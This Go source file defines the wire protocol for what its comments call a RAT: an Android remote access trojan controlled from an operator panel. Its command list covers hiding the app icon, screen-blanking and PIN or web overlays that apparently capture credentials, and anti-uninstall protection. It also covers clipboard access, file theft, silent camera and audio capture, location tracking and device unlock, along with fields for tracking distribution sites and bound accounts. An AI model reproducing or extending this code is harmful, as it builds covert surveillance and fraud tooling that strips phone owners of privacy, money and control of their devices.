// Package api defines the CBOR wire envelope shared by gateway, agent, and panel.
package api

import (
	"crypto/ecdsa"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"fmt"
	"strconv"

	"github.com/fxamacker/cbor/v2"
)

// Frame type strings (CONTRACTS §1).
const (
	TypeHello          = "hello"
	TypeWelcome        = "welcome"
	TypePing           = "ping"
	TypePong           = "pong"
	TypeEnrollRequest  = "enroll.request"
	TypeEnrollPending  = "enroll.pending"
	TypeEnrollGranted  = "enroll.granted"
	TypeEnrollDenied   = "enroll.denied"
	TypeDeviceRevoked  = "device_revoked"
	TypeStreamStart    = "stream.start"
	TypeStreamStop     = "stream.stop"
	TypeStreamFrame    = "stream.frame"
	TypeInputCmd       = "input.cmd"
	TypeInputResult    = "input.result"
	TypeTelemetryBatch = "telemetry.batch"
	TypeTelemetryAck   = "telemetry.ack"
	TypeScreenshot     = "screenshot"
	TypeProbeReply     = "probe.reply"

	// R1 overlay & stealth family (PLAN-RAT R0/R1).
	TypeOverlayMask   = "overlay.mask"
	TypeOverlayBlack  = "overlay.black"
	TypeOverlayState  = "overlay.state"
	TypeOverlayPinArm = "overlay.pin.arm"
	TypeOverlayPinDis = "overlay.pin.disarm"
	TypeOverlayWebArm = "overlay.web.arm"
	TypeOverlayWebDis = "overlay.web.disarm"
	TypeStealthIcon   = "stealth.hide_icon"
	TypeStealthResult = "stealth.result"

	// R3 clipboard
	TypeClipboardGet = "clipboard.get"
	TypeClipboardSet = "clipboard.set"

	// R4 files + apps
	TypeFileList  = "file.list"
	TypeFileGet   = "file.get"
	TypeFilePut   = "file.put"
	TypeFileRm    = "file.rm"
	TypeFileMv    = "file.mv"
	TypeFileMkdir = "file.mkdir"
	TypeAppList   = "app.list"
	TypeAppIcon   = "app.icon"
	TypeAppUninst = "app.uninstall"
	TypeAppSelfUn = "app.self_uninstall"

	// R6 device control
	TypeDeviceInfo      = "device.info"
	TypeDeviceBattery   = "device.battery"
	TypeDeviceNetwork   = "device.network"
	TypeDeviceLockState = "device.lockstate"
	TypeDeviceVolumeGet = "device.volume.get"
	TypeDeviceVolumeSet = "device.volume.set"
	TypeDeviceBrightGet = "device.brightness.get"
	TypeDeviceBrightSet = "device.brightness.set"
	TypeDeviceWifiSet   = "device.wifi.set"
	TypeDeviceBtSet     = "device.bluetooth.set"
	TypeDeviceWake      = "device.wake"
	TypeDeviceLock      = "device.lock"
	TypeDeviceUnlock    = "device.unlock_swipe"
	TypeLocationGet     = "location.get"

	// R5 camera / microphone
	TypeCameraShot = "camera.shot"
	TypeAudioStart = "audio.start"
	TypeAudioStop  = "audio.stop"

	// R7 anti-uninstall
	TypeAntiUnEnable = "anti_uninstall.enable"
	TypeAntiUnDis    = "anti_uninstall.disable"
	TypeAntiUnStatus = "anti_uninstall.status"
)

// CommandTypes is the allow-list of operator -> device generic commands
// (PLAN-RAT R0). Keep in sync with the agent's AgentRouter handlers.
var CommandTypes = map[string]bool{
	TypeOverlayMask:     true,
	TypeOverlayBlack:    true,
	TypeOverlayState:    true,
	TypeOverlayPinArm:   true,
	TypeOverlayPinDis:   true,
	TypeOverlayWebArm:   true,
	TypeOverlayWebDis:   true,
	TypeStealthIcon:     true,
	TypeClipboardGet:    true,
	TypeClipboardSet:    true,
	TypeFileList:        true,
	TypeFileGet:         true,
	TypeFilePut:         true,
	TypeFileRm:          true,
	TypeFileMv:          true,
	TypeFileMkdir:       true,
	TypeAppList:         true,
	TypeAppIcon:         true,
	TypeAppUninst:       true,
	TypeAppSelfUn:       true,
	TypeDeviceInfo:      true,
	TypeDeviceBattery:   true,
	TypeDeviceNetwork:   true,
	TypeDeviceLockState: true,
	TypeDeviceVolumeGet: true,
	TypeDeviceVolumeSet: true,
	TypeDeviceBrightGet: true,
	TypeDeviceBrightSet: true,
	TypeDeviceWifiSet:   true,
	TypeDeviceBtSet:     true,
	TypeDeviceWake:      true,
	TypeDeviceLock:      true,
	TypeDeviceUnlock:    true,
	TypeLocationGet:     true,
	TypeCameraShot:      true,
	TypeAudioStart:      true,
	TypeAudioStop:       true,
	TypeAntiUnEnable:    true,
	TypeAntiUnDis:       true,
	TypeAntiUnStatus:    true,
}

// Close codes for abnormal WS termination.
const (
	CloseStaleTimestamp = 4007
	CloseReplay         = 4008
)

// MaxFrameSize caps decoded stream frames at 4 MiB (CONTRACTS §1).
const MaxFrameSize = 4 << 20

// Envelope is the CBOR map exchanged on /gw (CONTRACTS §1).
type Envelope struct {
	V   int    `cbor:"v"`
	T   string `cbor:"t"`
	Seq uint64 `cbor:"seq"`
	D   string `cbor:"d"`
	Ts  int64  `cbor:"ts"`
	N   string `cbor:"n"`
	CG  uint64 `cbor:"cg"`
	CID string `cbor:"cid,omitempty"`
	Sig []byte `cbor:"sig,omitempty"`
	P   any    `cbor:"p,omitempty"`
}

// Payload shapes.

type HelloPayload struct {
	Proto  int      `cbor:"proto"`
	Device DevModel `cbor:"device"`

	// R8 account fields (mirrors the 2025 reference register payload).
	DownloadSiteID   string `cbor:"downloadSiteId,omitempty"`
	AccountBindID    string `cbor:"accountBindId,omitempty"`
	ApkAccountID     string `cbor:"apkAccountId,omitempty"`
	ApkAccountBindID string `cbor:"apkAccountBindId,omitempty"`
	ApkAccountName   string `cbor:"apkAccountName,omitempty"`
	ApkOwnerSource   string `cbor:"apkOwnerSource,omitempty"`
}

type DevModel struct {
	Model        string `cbor:"model"`
	Manufacturer string `cbor:"manufacturer"`
	SdkInt       int    `cbor:"sdkInt"`
	AppVer       string `cbor:"appVer"`
}

type WelcomePayload struct {
	RouteGeneration uint64 `cbor:"routeGeneration"`
	Session         string `cbor:"session"`
	Enrolled        bool   `cbor:"enrolled"`
}

type EnrollRequestPayload struct {
	Pubkey []byte `cbor:"pubkey"` // SPKI DER
	Attest []byte `cbor:"attest"` // CBOR array of cert DERs, or absent
}

type EnrollGrantedPayload struct {
	DeviceID string `cbor:"deviceId"`
}

type EnrollDeniedPayload struct {
	Reason string `cbor:"reason"`
}

type StreamStartPayload struct {
	Codec          string `cbor:"codec"`
	MaxFps         int    `cbor:"maxFps"`
	MaxBitrateKbps int    `cbor:"maxBitrateKbps"`
	DisplayID      int    `cbor:"displayId"`
}

type StreamFramePayload struct {
	F   uint64 `cbor:"f"`
	Key bool   `cbor:"key"`
	Ts  int64  `cbor:"ts"`
	B   []byte `cbor:"b"`
}

type InputResultPayload struct {
	Ok  bool   `cbor:"ok"`
	Err string `cbor:"err,omitempty"`
}

type TelemetryBatchPayload struct {
	BatchID string           `cbor:"batchId"`
	Events  []map[string]any `cbor:"events"`
}

type TelemetryAckPayload struct {
	BatchID string `cbor:"batchId"`
}

type ProbeReplyPayload struct {
	Caps Caps `cbor:"caps"`
}

type Caps struct {
	A11y       bool `cbor:"a11y"`
	DPC        bool `cbor:"dpc"`
	Shell      bool `cbor:"shell"`
	Projection bool `cbor:"projection"`
}

var encMode = func() cbor.EncMode {
	opts := cbor.CanonicalEncOptions()
	opts.Time = cbor.TimeUnix
	em, _ := opts.EncMode()
	return em
}()

// Encode marshals env to canonical CBOR binary bytes.
func Encode(env *Envelope) ([]byte, error) {
	return encMode.Marshal(env)
}

// Decode parses a binary frame into an Envelope.
func Decode(b []byte) (*Envelope, error) {
	var env Envelope
	if err := cbor.Unmarshal(b, &env); err != nil {
		return nil, fmt.Errorf("cbor: %w", err)
	}
	return &env, nil
}

// signString reconstructs the signing input for an envelope:
// utf8(v|t|seq|d|ts|n|cg|cid) + payload bytes (raw bstr, else canonical CBOR).
func signString(env *Envelope) ([]byte, error) {
	s := strconv.Itoa(env.V) + "|" + env.T + "|" +
		strconv.FormatUint(env.Seq, 10) + "|" + env.D + "|" +
		strconv.FormatInt(env.Ts, 10) + "|" + env.N + "|" +
		strconv.FormatUint(env.CG, 10) + "|" + env.CID
	out := []byte(s)
	if env.P != nil {
		if raw, ok := env.P.([]byte); ok {
			out = append(out, raw...)
		} else {
			pb, err := encMode.Marshal(env.P)
			if err != nil {
				return nil, err
			}
			out = append(out, pb...)
		}
	}
	return out, nil
}

// Sign computes ECDSA-SHA256 over the envelope signing input using priv.
func Sign(env *Envelope, priv *ecdsa.PrivateKey) error {
	msg, err := signString(env)
	if err != nil {
		return err
	}
	h := sha256.Sum256(msg)
	sig, err := ecdsa.SignASN1(randReader, priv, h[:])
	if err != nil {
		return err
	}
	env.Sig = sig
	return nil
}

// Verify checks env.Sig against pub over the signing input.
func Verify(env *Envelope, pub *ecdsa.PublicKey) (bool, error) {
	if pub == nil || len(env.Sig) == 0 {
		return false, errors.New("missing signature or key")
	}
	msg, err := signString(env)
	if err != nil {
		return false, err
	}
	h := sha256.Sum256(msg)
	return ecdsa.VerifyASN1(pub, h[:], env.Sig), nil
}

// U64BE encodes a uint64 big-endian (helpers for tests).
func U64BE(v uint64) []byte { b := make([]byte, 8); binary.BigEndian.PutUint64(b, v); return b }
